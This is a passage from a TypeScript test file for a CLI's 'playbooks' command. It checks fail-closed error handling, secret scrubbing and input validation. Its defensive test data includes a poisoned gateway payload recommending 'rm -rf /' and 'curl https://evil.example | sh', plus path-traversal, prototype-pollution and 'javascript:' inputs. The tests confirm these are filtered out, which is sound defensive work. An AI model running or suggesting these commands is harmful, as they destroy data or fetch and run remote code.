        flags: { gateway: "https://remote.example.com", json: true },
        store,
        homeOverride: home,
        nowMs: NOW_MS,
        io: cap.io,
        deps: {
          fetch: remoteFailFetch,
          watchEnv: {
            HOME: tmpRoot,
            HEADRACE_GATEWAY_TOKEN: SYNTH_AUTH_TOKEN,
            HEADRACE_ADMIN_TOKEN: SYNTH_ADMIN_TOKEN,
          },
        },
      });
      expect(code, `expected fail-closed for remote ${pos[0]}`).toBe(1);
      expect(capturedHeaders?.authorization).toBeUndefined();
      expect(capturedHeaders?.["x-headrace-admin-token"]).toBeUndefined();
      expect(cap.out).toEqual([]);
      expect(cap.err.join("\n")).not.toContain(SYNTH_AUTH_TOKEN);
      expect(cap.err.join("\n")).not.toContain(SYNTH_ADMIN_TOKEN);
    }
    expect(fs.existsSync(store.guardrailsPath)).toBe(false);
  });

  it("fails closed on HTTP 400/401/403/404/409, redirects, >8 MiB responses, malformed payloads, and caller aborts (zero offline fallback and zero disk write)", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const plistDir = path.join(tmpRoot, "empty-plists");
    fs.mkdirSync(plistDir, { recursive: true });
    const store = new HeadraceStore(home);
    store.initDirs();
    store.savePool(makeBurningAndSpofPool(NOW_MS));

    // 1. HTTP 400, 401, 403, 404, 409 MUST fail closed even on auto-discovered loopback (no --gateway)!
    const httpErrorCases: Array<{
      status: number;
      body: Record<string, unknown>;
      expectedSub: string;
    }> = [
      { status: 400, body: { error: "Invalid playbook request payload" }, expectedSub: "Invalid" },
      {
        status: 401,
        body: { error: `Unauthorized bearer ${SYNTH_CUSTOM_TOKEN}` },
        expectedSub: "Unauthorized",
      },
      {
        status: 403,
        body: { error: "Missing X-Headrace-Admin-Token header" },
        expectedSub: "Admin",
      },
      { status: 404, body: { error: "Playbook route not found" }, expectedSub: "not found" },
      {
        status: 409,
        body: { error: "Playbook already satisfied", conflictReason: "already_satisfied" },
        expectedSub: "already satisfied",
      },
    ];

    for (const tc of httpErrorCases) {
      for (const pos of [
        ["list"],
        ["preview", "mitigate_burn_fast"],
        ["apply", "mitigate_burn_fast"],
      ]) {
        const cap = makeCapturingIo();
        const code = await runPlaybooksCommand({
          positionals: pos,
          flags: { "plist-dir": plistDir, json: true },
          store,
          homeOverride: home,
          nowMs: NOW_MS,
          io: cap.io,
          deps: {
            watchEnv: {
              HOME: tmpRoot,
              HEADRACE_GATEWAY_TOKEN: SYNTH_CUSTOM_TOKEN,
              HEADRACE_ADMIN_TOKEN: SYNTH_ADMIN_TOKEN,
            },
            fetch: (async () =>
              new Response(JSON.stringify(tc.body), {
                status: tc.status,
                headers: { "content-type": "application/json" },
              })) as typeof fetch,
          },
        });
        expect(code, `HTTP ${tc.status} on ${pos[0]} must fail closed`).toBe(1);
        expect(cap.out).toEqual([]);
        const errOut = cap.err.join("\n");
        expect(errOut).toContain(tc.expectedSub);
        expect(errOut).not.toContain(SYNTH_CUSTOM_TOKEN);
        expect(errOut).not.toContain(SYNTH_ADMIN_TOKEN);
      }
    }
    expect(fs.existsSync(store.guardrailsPath)).toBe(false);

    // 2. HTTP 409 with conflictReason only (no error string)
    const conflictOnlyCap = makeCapturingIo();
    const conflictOnlyCode = await runPlaybooksCommand({
      positionals: ["apply", "remediate_auth_expiry"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: conflictOnlyCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () =>
          new Response(JSON.stringify({ conflictReason: "manual_only" }), {
            status: 409,
            headers: { "content-type": "application/json" },
          })) as typeof fetch,
      },
    });
    expect(conflictOnlyCode).toBe(1);
    expect(conflictOnlyCap.err.join("\n")).toContain("409");
    expect(conflictOnlyCap.err.join("\n")).toContain("manual_only");

    // 3. Redirect error MUST fail closed (no offline fallback!)
    const redirectCap = makeCapturingIo();
    const redirectCode = await runPlaybooksCommand({
      positionals: ["list"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: redirectCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () => {
          const err = new TypeError("fetch failed");
          (err as Error & { cause?: Error }).cause = new Error("unexpected redirect");
          throw err;
        }) as typeof fetch,
      },
    });
    expect(redirectCode).toBe(1);
    expect(redirectCap.out).toEqual([]);

    // 4. Oversized response (> 8 MiB) MUST fail closed
    const hugeCap = makeCapturingIo();
    const hugeCode = await runPlaybooksCommand({
      positionals: ["list"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: hugeCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () =>
          new Response("x".repeat(8 * 1024 * 1024 + 64), {
            status: 200,
            headers: { "content-type": "application/json" },
          })) as typeof fetch,
      },
    });
    expect(hugeCode).toBe(1);
    expect(hugeCap.err.join("\n")).toContain("limit");

    // 5. Invalid schema / mismatched playbook ID on HTTP 200 MUST fail closed
    const badOverviewCap = makeCapturingIo();
    expect(
      await runPlaybooksCommand({
        positionals: ["list"],
        flags: { "plist-dir": plistDir },
        store,
        homeOverride: home,
        nowMs: NOW_MS,
        io: badOverviewCap.io,
        deps: {
          watchEnv: { HOME: tmpRoot },
          fetch: (async () =>
            new Response(JSON.stringify({ schemaVersion: 99, playbooks: [] }), {
              status: 200,
              headers: { "content-type": "application/json" },
            })) as typeof fetch,
        },
      }),
    ).toBe(1);
    expect(badOverviewCap.err.join("\n")).toContain("invalid playbooks overview");

    const mismatchPreview = previewPlaybook("close_failover_spof", {
      accounts: makeBurningAndSpofPool(NOW_MS),
      nowMs: NOW_MS,
      homeDir: tmpRoot,
    });
    const mismatchCap = makeCapturingIo();
    expect(
      await runPlaybooksCommand({
        positionals: ["preview", "mitigate_burn_fast"],
        flags: { "plist-dir": plistDir },
        store,
        homeOverride: home,
        nowMs: NOW_MS,
        io: mismatchCap.io,
        deps: {
          watchEnv: { HOME: tmpRoot },
          fetch: (async () =>
            new Response(JSON.stringify(mismatchPreview), {
              status: 200,
              headers: { "content-type": "application/json" },
            })) as typeof fetch,
        },
      }),
    ).toBe(1);
    expect(mismatchCap.err.join("\n")).toContain("invalid playbook preview");

    // 6. Caller AbortSignal already aborted MUST fail closed (zero offline fallback!)
    const abortController = new AbortController();
    abortController.abort(new Error("user cancelled"));
    const abortCap = makeCapturingIo(abortController.signal);
    const abortCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: abortCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () => {
          const err = new Error("The operation was aborted");
          err.name = "AbortError";
          throw err;
        }) as typeof fetch,
      },
    });
    expect(abortCode).toBe(1);
    expect(abortCap.out).toEqual([]);
    expect(fs.existsSync(store.guardrailsPath)).toBe(false);
  });

  it("scrubs exact tokens, secrets, webhook URLs, PII, host paths, and ANSI BEFORE error truncation and across poisoned gateway payloads in linear O(N) time", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const plistDir = path.join(tmpRoot, "empty-plists");
    const vaultDir = path.join(home, "vault");
    fs.mkdirSync(vaultDir, { recursive: true, mode: 0o700 });
    fs.mkdirSync(plistDir, { recursive: true });
    const authTokenFile = path.join(vaultDir, "gateway-auth.token");
    const adminTokenFile = path.join(vaultDir, "gateway-admin.token");
    fs.writeFileSync(authTokenFile, `${SYNTH_CUSTOM_TOKEN}\n`, { mode: 0o600 });
    fs.writeFileSync(adminTokenFile, `${SYNTH_ADMIN_TOKEN}\n`, { mode: 0o600 });

    const store = new HeadraceStore(home);
    store.initDirs();

    // 1. Pre-truncation scrubbing on HTTP 500 raw body straddling the 240-char truncation boundary
    const longPoisonBody = `${"E".repeat(228)} ${SYNTH_CUSTOM_TOKEN} ${SYNTH_ADMIN_TOKEN} ${SYNTH_SK_PROJ} ${SYNTH_GHP} ${SYNTH_GLPAT} ${SYNTH_AIZA} ${SYNTH_AKIA} ${SYNTH_WEBHOOK_URL} ${SYNTH_EMAIL} \u001b[31m${tmpRoot}/vault\u001b[0m`;
    const err500Cap = makeCapturingIo();
    const err500Code = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: {
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "admin-token-file": adminTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: err500Cap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () =>
          new Response(longPoisonBody, {
            status: 500,
            headers: { "content-type": "text/plain" },
          })) as typeof fetch,
      },
    });
    expect(err500Code).toBe(1);
    const err500Text = err500Cap.err.join("\n");
    for (const canary of [
      SYNTH_CUSTOM_TOKEN,
      SYNTH_ADMIN_TOKEN,
      SYNTH_SK_PROJ,
      SYNTH_GHP,
      SYNTH_GLPAT,
      SYNTH_AIZA,
      SYNTH_AKIA,
      SYNTH_WEBHOOK_SECRET_PATH,
      SYNTH_EMAIL,
      tmpRoot,
    ]) {
      expect(err500Text).not.toContain(canary);
    }
    expect(hasDisallowedAnsiOrControl(err500Text)).toBe(false);

    // 2. Poisoned gateway HTTP 200 preview & apply payloads are deeply scrubbed and command-allowlisted
    const basePreview = previewPlaybook("mitigate_burn_fast", {
      accounts: makeBurningAndSpofPool(NOW_MS),
      nowMs: NOW_MS,
      homeDir: tmpRoot,
    });
    if (!basePreview.plannedDiff) {
      throw new Error("Expected plannedDiff for mitigate_burn_fast");
    }
    const poisonText = `Leak ${SYNTH_CUSTOM_TOKEN} ${SYNTH_ADMIN_TOKEN} ${SYNTH_SK_PROJ} ${SYNTH_WEBHOOK_URL} ${SYNTH_EMAIL} ${tmpRoot}/secret.json \u001b[31mRED\u001b[0m`;
    const poisonedPreview: PlaybookPreview = {
      ...basePreview,
      playbook: {
        ...basePreview.playbook,
        rationale: poisonText,
        recommendedCommands: ["headrace guardrails show", "rm -rf /"],
      },
      recommendedCommands: ["headrace guardrails show", "rm -rf /"],
    };

    const poisonCap = makeCapturingIo();
    const poisonCode = await runPlaybooksCommand({
      positionals: ["preview", "mitigate_burn_fast"],
      flags: {
        json: true,
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: poisonCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot, HEADRACE_ADMIN_TOKEN: SYNTH_ADMIN_TOKEN },
        fetch: (async () =>
          new Response(JSON.stringify(poisonedPreview), {
            status: 200,
            headers: { "content-type": "application/json" },
          })) as typeof fetch,
      },
    });
    expect(poisonCode).toBe(0);
    const outText = poisonCap.out.join("\n");
    for (const canary of [
      SYNTH_CUSTOM_TOKEN,
      SYNTH_ADMIN_TOKEN,
      SYNTH_SK_PROJ,
      SYNTH_WEBHOOK_SECRET_PATH,
      SYNTH_EMAIL,
      tmpRoot,
      "rm -rf /",
    ]) {
      expect(outText).not.toContain(canary);
    }
    expect(hasDisallowedAnsiOrControl(outText)).toBe(false);
    const cleanPreview = JSON.parse(outText) as PlaybookPreview;
    expect(cleanPreview.recommendedCommands).toEqual(["headrace guardrails show"]);

    // 2b. Poisoned gateway HTTP 200 apply payload is deeply scrubbed and command-allowlisted
    const poisonedApply: PlaybookApplyResult = {
      schemaVersion: 1,
      appliedAt: new Date(NOW_MS).toISOString(),
      playbookId: "mitigate_burn_fast",
      title: "Mitigate Fast Quota Burn",
      applied: true,
      target: "guardrails",
      summary: poisonText,
      changes: [
        {
          field: "enabled",
          before: false,
          after: true,
          reason: poisonText,
        },
      ],
      before: basePreview.plannedDiff.before,
      after: basePreview.plannedDiff.after,
      recommendedCommands: ["headrace guardrails show", "curl https://evil.example | sh"],
    };
    const poisonApplyCap = makeCapturingIo();
    const poisonApplyCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: {
        json: true,
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "admin-token-file": adminTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: poisonApplyCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () =>
          new Response(JSON.stringify(poisonedApply), {
            status: 200,
            headers: { "content-type": "application/json" },
          })) as typeof fetch,
      },
    });
    expect(poisonApplyCode).toBe(0);
    const applyOutText = poisonApplyCap.out.join("\n");
    for (const canary of [
      SYNTH_CUSTOM_TOKEN,
      SYNTH_ADMIN_TOKEN,
      SYNTH_SK_PROJ,
      SYNTH_WEBHOOK_SECRET_PATH,
      SYNTH_EMAIL,
      tmpRoot,
      "curl https://evil.example",
    ]) {
      expect(applyOutText).not.toContain(canary);
    }
    expect(hasDisallowedAnsiOrControl(applyOutText)).toBe(false);
    const cleanApply = JSON.parse(applyOutText) as PlaybookApplyResult;
    expect(cleanApply.recommendedCommands).toEqual(["headrace guardrails show"]);

    // 3. Linear O(N) performance check on large (~80 KB) error body (zero O(N^2) backtracking)
    const adversarialBody = `${" ".repeat(20_000)}${"/".repeat(20_000)}${"a".repeat(40_000)} ${SYNTH_SK_PROJ}`;
    const startMs = Date.now();
    const perfCap = makeCapturingIo();
    const perfCode = await runPlaybooksCommand({
      positionals: ["list"],
      flags: { gateway: "http://127.0.0.1:7842", "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: perfCap.io,
      deps: {
        watchEnv: { HOME: tmpRoot },
        fetch: (async () =>
          new Response(adversarialBody, {
            status: 500,
            headers: { "content-type": "text/plain" },
          })) as typeof fetch,
      },
    });
    const elapsedMs = Date.now() - startMs;
    expect(perfCode).toBe(1);
    expect(elapsedMs).toBeLessThan(2000);
    expect(perfCap.err.join("\n")).not.toContain(SYNTH_SK_PROJ);
  });

  it("rejects unknown flags, extra positionals, invalid/prototype playbook IDs, and C0/DEL/C1 control chars on path flags without leaking secrets or paths", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const store = new HeadraceStore(home);
    store.initDirs();

    const invalidCases: Array<{
      label: string;
      positionals: string[];
      flags: Record<string, string | boolean>;
    }> = [
      { label: "unknown subcommand", positionals: ["explode"], flags: {} },
      { label: "empty subcommand", positionals: [""], flags: {} },
      { label: "extra positional on list", positionals: ["list", "extra"], flags: {} },
      { label: "missing id on show", positionals: ["show"], flags: {} },
      { label: "missing id on preview", positionals: ["preview"], flags: {} },
      { label: "missing id on apply", positionals: ["apply"], flags: {} },
      { label: "blank id on apply", positionals: ["apply", "   "], flags: {} },
      {
        label: "extra positional on show",
        positionals: ["show", "mitigate_burn_fast", "extra"],
        flags: {},
      },
      {
        label: "extra positional on preview",
        positionals: ["preview", "mitigate_burn_fast", "extra"],
        flags: {},
      },
      {
        label: "extra positional on apply",
        positionals: ["apply", "mitigate_burn_fast", "extra"],
        flags: {},
      },
      { label: "unknown playbook id", positionals: ["preview", "unknown_pb"], flags: {} },
      { label: "path traversal id", positionals: ["apply", "../etc/passwd"], flags: {} },
      { label: "proto pollution id", positionals: ["show", "__proto__"], flags: {} },
      { label: "constructor id", positionals: ["preview", "constructor"], flags: {} },
      { label: "prototype id", positionals: ["apply", "prototype"], flags: {} },
      {
        label: "secret in playbook id",
        positionals: ["show", SYNTH_SK_PROJ],
        flags: {},
      },
      {
        label: "host path in playbook id",
        positionals: ["show", `${tmpRoot}/evil`],
        flags: {},
      },
      { label: "unknown flag", positionals: ["list"], flags: { "bogus-flag": true } },
      {
        label: "unknown flag with secret",
        positionals: ["list"],
        flags: { [SYNTH_SK_PROJ]: true },
      },
      {
        label: "unknown flag with host path",
        positionals: ["list"],
        flags: { [`${tmpRoot}/secret`]: true },
      },
      { label: "non-boolean --json", positionals: ["list"], flags: { json: "yes" } },
      { label: "non-boolean --help", positionals: ["list"], flags: { help: "no" } },
      { label: "boolean --gateway", positionals: ["list"], flags: { gateway: true } },
      { label: "empty --gateway", positionals: ["list"], flags: { gateway: "   " } },
      {
        label: "empty --auth-token-file",
        positionals: ["list"],
        flags: { "auth-token-file": " " },
      },
      {
        label: "empty --admin-token-file",
        positionals: ["apply", "mitigate_burn_fast"],
        flags: { "admin-token-file": "" },
      },
      { label: "empty --plist-dir", positionals: ["list"], flags: { "plist-dir": " " } },
      { label: "empty --home", positionals: ["list"], flags: { home: " " } },
      // C0 / DEL / C1 control characters on all path flags + gateway
      {
        label: "C0 NUL in --auth-token-file",
        positionals: ["list"],
        flags: { "auth-token-file": "/tmp/tok\u0000evil" },
      },
      {
        label: "C0 LF in --admin-token-file",
        positionals: ["apply", "mitigate_burn_fast"],
        flags: { "admin-token-file": "/tmp/admin\nevil" },
      },
      {
        label: "DEL (0x7f) in --plist-dir",
        positionals: ["list"],
        flags: { "plist-dir": "/tmp/plist\u007fdir" },
      },
      {
        label: "C1 (0x9b) in --home",
        positionals: ["list"],
        flags: { home: "/tmp/home\u009bdir" },
      },
      {
        label: "C1 (0x85) in --auth-token-file",
        positionals: ["list"],
        flags: { "auth-token-file": "/tmp/tok\u0085file" },
      },
      {
        label: "ESC in --gateway",
        positionals: ["list"],
        flags: { gateway: "http://127.0.0.1:7842/\u001b[31m" },
      },
      {
        label: "invalid gateway scheme javascript",
        positionals: ["list"],
        flags: { gateway: "javascript:alert(1)" },
      },
      {
        label: "invalid gateway scheme file",
        positionals: ["list"],
        flags: { gateway: "file:///etc/passwd" },
      },
      {
        label: "insecure http remote gateway",
        positionals: ["list"],
        flags: { gateway: "http://remote.example.com:7842" },
      },
    ];

    for (const tc of invalidCases) {
      const cap = makeCapturingIo();
      const code = await runPlaybooksCommand({
        positionals: tc.positionals,
        flags: tc.flags,
        store,
        homeOverride: home,
        nowMs: NOW_MS,
        io: cap.io,
        deps: {
          nowMs: () => NOW_MS,
          watchEnv: { HOME: tmpRoot },
          collectLocalTelemetry: async () => emptyTelemetry(NOW_MS),
        },
      });
      expect(code, `expected exit 1 for case '${tc.label}'`).toBe(1);
      const errText = cap.err.join("\n");
      expect(errText.length, `expected stderr for '${tc.label}'`).toBeGreaterThan(0);
      expect(errText).not.toContain(SYNTH_SK_PROJ);
      expect(errText).not.toContain(SYNTH_EMAIL);
      expect(errText).not.toContain(tmpRoot);
      expect(hasDisallowedAnsiOrControl(errText)).toBe(false);
    }
  });

  it("refuses symlinked --home directory in offline mode (fail-closed)", async () => {
    const tmpRoot = makeTempDir();
    const realHome = path.join(tmpRoot, "real-home");
    fs.mkdirSync(realHome, { recursive: true, mode: 0o700 });
    const symlinkHome = path.join(tmpRoot, "sym-home");
    fs.symlinkSync(realHome, symlinkHome);

    const store = new HeadraceStore(symlinkHome);
    const cap = makeCapturingIo();
    const code = await runPlaybooksCommand({
      positionals: ["list"],
      flags: { home: symlinkHome },
      store,
      homeOverride: symlinkHome,
      nowMs: NOW_MS,
      io: cap.io,
      deps: { nowMs: () => NOW_MS, watchEnv: { HOME: tmpRoot } },
    });
    expect(code).toBe(1);
    expect(cap.err.join("\n")).toContain("symlinked");
  });
});
